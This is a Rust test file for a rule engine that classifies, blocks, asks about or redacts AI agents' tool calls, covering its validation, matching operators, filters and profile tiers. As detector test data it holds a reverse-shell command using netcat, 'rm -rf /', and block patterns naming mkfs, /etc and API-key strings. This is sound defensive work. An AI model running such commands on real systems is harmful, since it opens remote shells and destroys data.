/// What an MCP call does not state cannot decide whether its user is asked.
#[test]
fn a_rule_that_asks_takes_no_model_and_no_app_filter() {
    let rule = |kind: &str, field: &str| -> Rule {
        serde_json::from_value(serde_json::json!({
            "id": "T-1", "risk": "caution", "phase": "response", "scope": "tool_calls", "match": [],
            "action": {"kind": kind}, field: "claude-*",
        }))
        .expect("rule")
    };
    for field in ["model_filter", "app_filter"] {
        assert!(matches!(validate(&rule("ask", field)), Err(ValidationError::AskTakesNoFilter { filter }) if filter == field));
        assert!(validate(&rule("block", field)).is_ok());
    }
    assert!(validate(&rule("ask", "mcp_server_filter")).is_ok());
}

/// An action of a newer release restricts the call; dropping the rule, as a
/// malformed row is, would allow it.
#[test]
fn a_stored_action_of_a_newer_release_blocks_and_a_malformed_one_is_an_error() {
    use serde_json::json;
    assert_eq!(stored_action(json!({"kind": "of_a_newer_release"})).unwrap().kind(), ActionKind::Block);
    assert_eq!(stored_action(json!({"kind": "ask"})).unwrap().kind(), ActionKind::Ask);
    assert_eq!(stored_action(json!({"kind": "classify"})).unwrap().kind(), ActionKind::Classify);
    assert!(stored_action(json!({"kind": "substitute"})).is_err());
    assert!(stored_action(json!({})).is_err());

    let rule = |kind: &str| json!({
        "id": "R", "risk": "danger", "phase": "response", "scope": "tool_calls", "action": {"kind": kind},
    });
    assert_eq!(stored_rule(rule("of_a_newer_release")).unwrap().action.kind(), ActionKind::Block);
    assert_eq!(stored_rule(rule("ask")).unwrap().action.kind(), ActionKind::Ask);
    // What a client writes is refused, not read as a block.
    assert!(serde_json::from_value::<Rule>(rule("of_a_newer_release")).is_err());
    assert!(stored_rule(json!({"id": "R"})).is_err());
}

/// Only a tool call can be asked about: nothing else has a client waiting
/// that can put a question to its user.
#[test]
fn ask_is_accepted_on_a_tool_call_alone() {
    for phase in [Phase::Request, Phase::Response] {
        for scope in [
            Scope::ToolDefinitions, Scope::ToolCalls, Scope::ToolResults, Scope::ResourceReads,
            Scope::PromptInvocations, Scope::AgentCalls,
        ] {
            let expected = (phase, scope) == (Phase::Response, Scope::ToolCalls);
            assert_eq!(scope_allows_action(phase, scope, ActionKind::Ask), expected, "{phase:?} {scope:?}");
        }
    }
}

/// One rule, on every operator: **an empty pattern matches nothing.**
/// `validate` refuses to store one, so a condition carrying one arrived
/// from a newer admin or a hand-edited row — and an empty pattern that
/// matched everything would silently widen a narrow rule into a blanket
/// one, which is the direction that costs something.
///
/// Each operator also gets a live pattern that matches and one that does
/// not. Both are load-bearing: a guard asserted only by its refusals goes
/// on passing after the operator stops matching at all, and one asserted
/// only by its matches goes on passing after it starts matching
/// everything.
#[test]
fn an_empty_pattern_matches_nothing_on_every_operator() {
    // op, empty pattern, one that matches the subject, one that does not, subject
    let table: Vec<(Op, Value, Value, Value, &str)> = vec![
        (Op::Glob, json!(""), json!("*reboot*"), json!("*mkfs*"), "sudo reboot"),
        (Op::ContainsAny, json!([""]), json!(["boot"]), json!(["mkfs"]), "rebooted"),
        (
            Op::ContainsWordAny,
            json!([""]),
            json!(["reboot"]),
            json!(["mkfs"]),
            "please reboot now",
        ),
        (Op::Regex, json!(""), json!("re+boot"), json!("mkfs"), "please reboot now"),
        (Op::Equals, json!(""), json!("shell_exec"), json!("read_file"), "shell_exec"),
        (Op::In, json!([""]), json!(["shell_exec"]), json!(["read_file"]), "shell_exec"),
        (
            Op::Detector,
            json!(""),
            json!("is_reverse_shell"),
            json!("is_imds_request"),
            "nc -e /bin/sh 10.0.0.1 4444",
        ),
    ];
    for op in every_op() {
        let (_, empty, hit, miss, subject) = table
            .iter()
            .find(|(o, ..)| *o == op)
            .unwrap_or_else(|| panic!("{op:?} has no row in the operator table"));
        let cond = |value: &Value| MatchCondition {
            target: "any_arg".to_string(),
            op,
            value: value.clone(),
        };
        assert!(
            !condition_matches(&cond(empty), subject),
            "{op:?}: an empty pattern must match nothing"
        );
        assert!(
            condition_matches(&cond(hit), subject),
            "{op:?}: the live pattern must match"
        );
        assert!(
            !condition_matches(&cond(miss), subject),
            "{op:?}: a pattern that does not match must not match"
        );
    }
}

/// The list-valued operators, on the shapes a scalar one cannot have: an
/// empty list, a value that is not a list at all, and a list holding a
/// non-string. Each must match nothing rather than fall through.
#[test]
fn a_list_operator_given_no_usable_list_matches_nothing() {
    for op in [Op::ContainsAny, Op::ContainsWordAny, Op::In] {
        let cond = |value: Value| MatchCondition {
            target: "any_arg".to_string(),
            op,
            value,
        };
        for value in [json!([]), json!("not-a-list"), json!(null), json!([7])] {
            assert!(
                !condition_matches(&cond(value.clone()), "shell_exec"),
                "{op:?} with {value}"
            );
        }
        // Positive control, in this test rather than a sibling: without it every
        // assertion above still passes with the operator matching nothing at all,
        // which is the state they exist to distinguish from.
        assert!(
            condition_matches(&cond(json!(["shell_exec"])), "shell_exec"),
            "{op:?} must still match a usable list"
        );
    }
}

/// `classify_tool_call` builds the axes a rule's filters are matched
/// against. A dropped axis does not fail — it makes every rule filtered on
/// that axis stop firing, silently.
#[test]
fn classify_tool_call_carries_the_model_and_mcp_server_axes() {
    let profiles = FieldProfileSet::new(vec![fp(
        "shell_exec",
        "Bash",
        "command",
        Normalizer::Shell,
        100,
    )]);
    let model_scoped = Rule {
        model_filter: Some("gpt-4*".to_string()),
        ..classify_rule_for_tool_id("shell_exec", "danger")
    };
    let hit = classify_tool_call(
        std::slice::from_ref(&model_scoped),
        Some("gpt-4o"),
        None,
        Some(&profiles), None,
        "Bash",
        None,
    );
    assert_eq!(hit.risk, "danger", "the model axis must reach the filter");
    let miss = classify_tool_call(
        std::slice::from_ref(&model_scoped),
        Some("claude-3"),
        None,
        Some(&profiles), None,
        "Bash",
        None,
    );
    assert_eq!(miss.risk, "unknown", "a different model must not match");

    let mcp_profiles = FieldProfileSet::new(vec![{
        let mut p = fp("read_file", "read_file", "path", Normalizer::Path, 100);
        p.mcp_server = Some("filesystem".to_string());
        p
    }]);
    let server_scoped = Rule {
        mcp_server_filter: Some("filesystem".to_string()),
        ..classify_rule_for_tool_id("read_file", "caution")
    };
    let mcp_hit = classify_tool_call(
        std::slice::from_ref(&server_scoped),
        None,
        None,
        Some(&mcp_profiles), None,
        "mcp__filesystem__read_file",
        None,
    );
    assert_eq!(
        mcp_hit.risk, "caution",
        "the mcp_server axis must reach the filter"
    );
}

/// The two operator-visible strings on a `RiskResult`. Both are read by the
/// UI and by the audit chip, and both are derived rather than stored — an
/// empty one reads as "no rule matched" on a row where one did.
#[test]
fn a_risk_result_reports_the_action_and_the_pattern_that_matched() {
    let profiles = FieldProfileSet::new(vec![fp(
        "shell_exec",
        "Bash",
        "command",
        Normalizer::Shell,
        100,
    )]);
    let cases: Vec<(RuleAction, &str)> = vec![
        (RuleAction::Classify, "classify"),
        (RuleAction::Block, "block"),
        (RuleAction::Ask, "ask"),
        (
            RuleAction::Replace {
                regex: None,
                with: Some("[gone]".to_string()),
                drop: false,
            },
            "replace",
        ),
    ];
    for (action, expected) in cases {
        let rule = Rule {
            action,
            ..classify_rule_for_tool_id("shell_exec", "danger")
        };
        let out = classify_tool_call(&[rule], None, None, Some(&profiles), None, "Bash", None);
        assert_eq!(out.action, expected);
        assert_eq!(
            out.pattern.as_deref(),
            Some("shell_exec"),
            "the pattern is the matched condition's own value"
        );
    }
    // A list-valued op summarises as the joined list, not as the first item.
    let listed = Rule {
        conditions: vec![MatchCondition {
            target: "tool_id".to_string(),
            op: Op::In,
            value: json!(["shell_exec", "read_file"]),
        }],
        ..classify_rule_for_tool_id("shell_exec", "danger")
    };
    let out = classify_tool_call(&[listed], None, None, Some(&profiles), None, "Bash", None);
    assert_eq!(out.pattern.as_deref(), Some("shell_exec, read_file"));
    // No rule matched: the synthetic fallback, whose action is `allow`.
    let none = classify_tool_call(&[], None, None, Some(&profiles), None, "Bash", None);
    assert_eq!(none.action, "allow");
    assert_eq!(none.pattern, None);
}

/// The priority a rule gets when the wire omits it. It is the sort key for
/// the whole engine, so a different default silently reorders every rule an
/// operator never set one on.
#[test]
fn a_rule_omitting_priority_deserialises_to_the_documented_default() {
    let r: Rule = serde_json::from_value(json!({
        "id": "ASI02-06",
        "risk": "danger",
        "phase": "response",
        "scope": "tool_calls",
        "conditions": [{"target": "tool_id", "op": "equals", "value": "shell_exec"}],
        "action": {"kind": "block"},
    }))
    .expect("a rule with only its required fields must deserialise");
    assert_eq!(r.priority, 100);
    assert!(r.enabled, "a rule is enabled unless the wire says otherwise");
}

/// Every rule names itself: the id is what a blocked-tool banner, a
/// transform diff and the activity map key on, so a rule without one does
/// not decode. The same rule with its id is the control.
#[test]
fn a_rule_without_an_id_does_not_deserialise() {
    let mut rule = json!({
        "risk": "danger",
        "phase": "response",
        "scope": "tool_calls",
        "match": [{"target": "tool_id", "op": "equals", "value": "shell_exec"}],
        "action": {"kind": "block"},
    });
    assert!(serde_json::from_value::<Rule>(rule.clone()).is_err());
    rule["id"] = json!("ASI02-06");
    let r: Rule = serde_json::from_value(rule).expect("the same rule with its id decodes");
    assert_eq!(r.id, "ASI02-06");
}

/// A needle carrying the form separator is refused for the same reason an
/// empty one is: no canonical value can contain it, so the rule would store,
/// display, and never fire. The same needles without it are the control.
#[test]
fn validate_refuses_a_needle_that_carries_the_form_separator() {
    let base = classify_rule_for_tool_id("shell_exec", "danger");
    let with = |op: Op, value: Value| Rule {
        conditions: vec![MatchCondition {
            target: "arg.command".to_string(),
            op,
            value,
        }],
        ..base.clone()
    };
    assert_matches!(validate(&with(Op::ContainsAny, json!(["rm -rf"]))), Ok(()));
    assert_matches!(validate(&with(Op::Glob, json!("*/etc/*"))), Ok(()));
    assert_matches!(
        validate(&with(Op::ContainsAny, json!(["rm\u{0}-rf"]))),
        Err(ValidationError::NeedleCarriesFormSeparator { .. })
    );
    assert_matches!(
        validate(&with(Op::Glob, json!("*/etc\u{0}/*"))),
        Err(ValidationError::NeedleCarriesFormSeparator { .. })
    );
}

/// A list-valued condition must carry at least one non-empty string. The
/// accepted case is the control: an empty needle is refused HERE precisely
/// so the matcher never has to decide what one means.
#[test]
fn validate_refuses_an_array_value_that_holds_an_empty_string() {
    let base = classify_rule_for_tool_id("shell_exec", "danger");
    let with_value = |value: Value| Rule {
        conditions: vec![MatchCondition {
            target: "any_arg".to_string(),
            op: Op::ContainsWordAny,
            value,
        }],
        ..base.clone()
    };
    assert_matches!(validate(&with_value(json!(["reboot"]))), Ok(()));
    assert_matches!(validate(&with_value(json!(["reboot", "mkfs"]))), Ok(()));
    assert_matches!(
        validate(&with_value(json!([]))),
        Err(ValidationError::InvalidArrayValue)
    );
    assert_matches!(
        validate(&with_value(json!(["reboot", ""]))),
        Err(ValidationError::InvalidArrayValue)
    );
    assert_matches!(
        validate(&with_value(json!([""]))),
        Err(ValidationError::InvalidArrayValue)
    );
    assert_matches!(
        validate(&with_value(json!(["reboot", 7]))),
        Err(ValidationError::InvalidArrayValue)
    );
    assert_matches!(
        validate(&with_value(json!("reboot"))),
        Err(ValidationError::InvalidArrayValue)
    );
}

/// `Replace` with every field at its default rewrites the match to the
/// `[redacted]` sentinel — almost never what the operator meant. Each of
/// the three explicit choices stands on its own, and all three must, or the
/// refusal below would be rejecting a legitimate rule instead.
#[test]
fn validate_requires_replace_to_name_one_explicit_choice() {
    let base = classify_rule_for_tool_id("shell_exec", "danger");
    let with_action = |action: RuleAction| Rule {
        action,
        ..base.clone()
    };
    for explicit in [
        RuleAction::Replace {
            regex: Some("sk-[a-z0-9]+".to_string()),
            with: None,
            drop: false,
        },
        RuleAction::Replace {
            regex: None,
            with: Some("[gone]".to_string()),
            drop: false,
        },
        RuleAction::Replace {
            regex: None,
            with: None,
            drop: true,
        },
    ] {
        assert_matches!(validate(&with_action(explicit)), Ok(()));
    }
    assert_matches!(
        validate(&with_action(RuleAction::Replace {
            regex: None,
            with: None,
            drop: false,
        })),
        Err(ValidationError::AmbiguousReplaceAction)
    );
}

/// Tier precedence through the GLOB path. The literal index and the glob
/// list are separate lookups that both have to respect the tier, and the
/// existing precedence cases all register literal patterns — so a glob
/// profile matching out of its own tier is invisible to them.
#[test]
fn a_glob_profile_only_matches_inside_its_own_tier() {
    let generic = fp("generic_read", "read*", "path", Normalizer::Path, 100);
    let scoped = {
        let mut p = fp("fs_read", "read*", "path", Normalizer::Path, 100);
        p.mcp_server = Some("filesystem".to_string());
        p
    };
    let set = FieldProfileSet::new(vec![generic, scoped]);
    // The MCP tier is probed first and wins when its scope key is present.
    assert_eq!(
        set.resolve_tool_id("read_file", None, Some("filesystem")),
        Some("fs_read")
    );
    // With no MCP scope the MCP-tier profile is not a candidate at all, and
    // the generic one answers — it is not that it merely ranks lower.
    assert_eq!(
        set.resolve_tool_id("read_file", None, None),
        Some("generic_read")
    );
    // A different server does not reach the profile scoped to `filesystem`.
    assert_eq!(
        set.resolve_tool_id("read_file", None, Some("postgres")),
        Some("generic_read")
    );
    assert_eq!(set.resolve_tool_id("write_file", None, None), None);
}

/// The same tier discipline on the all-fields lookup that backs `any_arg` —
/// a different code path from `find_tool_profile`, with its own tier test.
/// The two profiles differ only in NORMALISER, which is what makes the
/// resolved value say which tier answered: the identity normaliser leaves
/// the spacing that `shell` folds.
#[test]
fn any_arg_over_glob_profiles_takes_the_higher_tier_normaliser() {
    let generic = fp("generic_exec", "*sh", "command", Normalizer::Raw, 100);
    let scoped = {
        let mut p = fp("app_exec", "*sh", "command", Normalizer::Shell, 100);
        p.app_filter = Some("claude-code".to_string());
        p
    };
    let set = FieldProfileSet::new(vec![generic, scoped]);
    let args = json!({"command": "rm   -rf   /"});
    let resolve_for = |app: Option<&str>| {
        ToolCallResolver {
            name: "bash",
            arguments: Some(&args),
            field_profiles: Some(&set),
            app_id: app,
            mcp_server: None,
            tool_id: None,
        }
        .resolve("any_arg")
    };
    assert_eq!(sole_form(resolve_for(Some("claude-code"))).as_deref(), Some("rm -rf /"));
    assert_eq!(sole_form(resolve_for(Some("cursor"))).as_deref(), Some("rm   -rf   /"));
    assert_eq!(sole_form(resolve_for(None)).as_deref(), Some("rm   -rf   /"));
}

#[test]
fn a_profile_set_reports_its_own_contents() {
    let empty = FieldProfileSet::new(vec![]);
    assert_eq!(empty.len(), 0);
    assert!(empty.is_empty());
    assert_eq!(empty.iter().count(), 0);

    let two = FieldProfileSet::new(vec![
        fp("shell_exec", "Bash", "command", Normalizer::Shell, 100),
        fp("read_file", "Read", "path", Normalizer::Path, 100),
    ]);
    assert_eq!(two.len(), 2);
    assert!(!two.is_empty());
    assert_eq!(two.iter().count(), 2);
    let mut ids: Vec<&str> = two.iter().map(|p| p.tool_id.as_str()).collect();
    ids.sort_unstable();
    assert_eq!(ids, ["read_file", "shell_exec"]);
}

/// Pipe-alternation is the only compound syntax the glob matcher has, and
/// this split is what lets a purely literal alternation be indexed. An
/// empty alternate must be DROPPED: registered, it would be a literal key
/// matching the empty tool name.
#[test]
fn pattern_alternates_splits_on_pipes_and_drops_the_empties() {
    assert_eq!(pattern_alternates("Read|Edit"), vec!["Read", "Edit"]);
    assert_eq!(pattern_alternates(" Read | Edit "), vec!["Read", "Edit"]);
    assert_eq!(pattern_alternates("Read"), vec!["Read"]);
    assert_eq!(pattern_alternates("Read||Edit|"), vec!["Read", "Edit"]);
    assert!(pattern_alternates("||").is_empty());
    assert!(pattern_alternates("").is_empty());

    assert!(alternate_is_literal("Read"));
    assert!(alternate_is_literal("read_file"));
    assert!(!alternate_is_literal("*read*"));
    assert!(!alternate_is_literal("read*"));
}

/// The underscore is the only punctuation a `field` or `tool_id` may carry,
/// and every existing case for this guard is a rejection. Without the
/// accepting one the guard would keep passing with `_` itself refused —
/// which would reject `shell_exec`, the canonical id in every seed.
#[test]
fn a_profile_may_use_the_underscore_that_is_its_only_punctuation() {
    let mut p = fp("shell_exec", "Bash", "target_file", Normalizer::Path, 100);
    p.wire_field = Some("targetFile".to_string());
    assert_matches!(validate_field_profile(&p), Ok(()));

    let plain = fp("readfile", "Read", "path", Normalizer::Path, 100);
    assert_matches!(validate_field_profile(&plain), Ok(()));
}

/// The `server_type` autocomplete list. It is a suggestion rather than a
/// gate, so nothing else fails when it empties — the UI just silently stops
/// offering the tags the protocol parsers actually stamp.
#[test]
fn known_server_tool_types_names_every_tag_the_parsers_stamp() {
    let known = known_server_tool_types();
    let tags: Vec<&str> = known.iter().map(|k| k.server_type.as_str()).collect();
    assert_eq!(
        tags,
        ["web_search_20250305", "web_search_preview", "google_search"]
    );
    assert!(
        known
            .iter()
            .all(|k| !k.label.is_empty() && !k.description.is_empty()),
        "every entry carries the label and description the UI renders"
    );
}


/// The server filter's claim, for a server name and a filter of plain
/// name characters (no glob, no `|`): it admits the server exactly when
/// the two are the same name once case is ignored and `_` read as `-`.
/// It claims nothing about a glob beyond [`matches_glob`]'s own reading.
mod server_filter_properties {
    use super::*;
    use proptest::prelude::*;

    fn with_filter(filter: &str) -> Rule {
        Rule { mcp_server_filter: Some(filter.to_string()), ..classify_rule_for_tool_id("web_fetch", "caution") }
    }

    fn fold(s: &str) -> String {
        s.to_lowercase().replace('_', "-")
    }

    proptest! {
        #[test]
        fn a_filter_admits_exactly_its_own_name_up_to_case_and_dash(
            server in "[a-zA-Z0-9_-]{1,12}",
            filter in "[a-zA-Z0-9_-]{1,12}",
        ) {
            prop_assert_eq!(applies_to_server(&with_filter(&filter), Some(&server)), fold(&server) == fold(&filter));
        }

        #[test]
        fn a_spelling_of_the_filter_is_admitted(
            filter in "[a-z0-9_-]{1,12}",
            flips in proptest::collection::vec(any::<bool>(), 12),
        ) {
            let server: String = filter
                .chars()
                .zip(flips.iter())
                .map(|(c, flip)| match (c, *flip) {
                    ('-', true) => '_',
                    ('_', true) => '-',
                    (c, true) => c.to_ascii_uppercase(),
                    (c, false) => c,
                })
                .collect();
            prop_assert!(applies_to_server(&with_filter(&filter), Some(&server)));
            prop_assert!(!applies_to_server(&with_filter(&filter), None));
        }
    }
}
